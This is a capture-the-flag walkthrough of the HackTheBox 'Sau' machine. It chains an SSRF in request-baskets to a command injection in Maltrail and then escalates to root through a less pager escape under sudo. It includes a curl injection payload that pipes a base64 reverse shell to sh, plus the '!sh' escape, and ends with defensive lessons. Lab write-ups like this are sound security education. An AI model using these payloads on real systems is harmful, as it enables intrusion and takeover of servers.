# HackTheBox — Sau Machine Walkthrough: SSRF Chaining & Service Enumeration

> [!IMPORTANT]
> **Verified Publication Record** — Originally published on `horus405.github.io/posts/Sau-Walkthrough/` (`2023-07-10`). Conducted in an authorized HackTheBox lab environment (`10.129.22.167`).

## 1. Problem Statement & Target Profile

`Sau` is a Linux machine on HackTheBox focused on network enumeration, **Server-Side Request Forgery (SSRF)** across filtered internal ports, command injection in vulnerable web services, and `sudo` privilege escalation via pager invocation.

| Attribute | Value |
| :--- | :--- |
| **Target Machine** | `Sau` (HackTheBox) |
| **Operating System** | Linux |
| **Difficulty** | Easy |
| **Core Concepts** | Enumeration, SSRF Pivoting, Command Injection, `systemctl` Privilege Escalation |

## 2. Enumeration

Initial port scanning with `nmap` identifies exposed TCP services and filtered ports:

```bash
nmap -sC -sV -p- 10.129.22.167
```

Key observations from the scan:
- **Port 22 (`open`)**: OpenSSH.
- **Port 80 (`filtered`)**: Internal HTTP service blocked by firewall rules from direct external connections.
- **Port 55555 (`open`)**: Publicly accessible `request-baskets` web application (v1.2.1).

## 3. Vulnerability Analysis: SSRF in `request-baskets`

Inspecting the `request-baskets` service on port `55555` reveals a basket forwarding feature (`forward_url`) that instructs the server to proxy incoming HTTP requests to an arbitrary backend URL (`CVE-2023-27163`).

Because port `80` is filtered externally, we can configure a basket on port `55555` with:
- **Forward URL**: `http://127.0.0.1:80`
- **Proxy Response**: Enabled (`expand_path: true`, `insecure_tls: true`)

## 4. Chaining SSRF to Internal `Maltrail` Service

Navigating to our created basket URL proxies traffic directly to `127.0.0.1:80`, exposing an internal **Maltrail (v0.53)** instance.

Maltrail v0.53 contains an unauthenticated OS command injection vulnerability in its `/login` endpoint within the `username` parameter, which passes unsanitized input into a shell call (`subprocess.check_output`).

```bash
# Forwarding payload through the SSRF basket endpoint to /login
curl 'http://10.129.22.167:55555/<basket_name>/login' \
  --data 'username=;`echo+"<base64_reverse_shell>"+|+base64+-d+|+sh`'
```

## 5. Privilege Escalation (`sudo systemctl status`)

Once authenticated as the `puma` user, checking `sudo -l` reveals permission to run `/usr/bin/systemctl status trail.service` without a password:

```bash
$ sudo -l
User puma may run the following commands on sau:
    (ALL : ALL) NOPASSWD: /usr/bin/systemctl status trail.service
```

When `systemctl status` outputs service logs that exceed the terminal height, it invokes `less` as the default pager with `root` privileges. Typing `!sh` inside the `less` pager spawns an elevated root shell.

## 6. Root-Cause Analysis & Defensive Lessons

1. **Unvalidated Server-Side Forwarding**: Proxying user-supplied URLs without restricting loopback (`127.0.0.0/8`) and RFC1918 internal ranges allows attackers to bypass perimeter packet filters.
2. **Shell Invocation in Authentication Handlers**: Passing untrusted HTTP form parameters into shell-interpreted commands creates trivial RCE.
3. **Interactive Pagers Under `sudo`**: Running `systemctl status` under `sudo` without `--no-pager` or `SYSTEMD_PAGER=""` allows trivial shell escapes via `less`.

## 7. References

- Original Walkthrough: `https://horus405.github.io/posts/Sau-Walkthrough/`
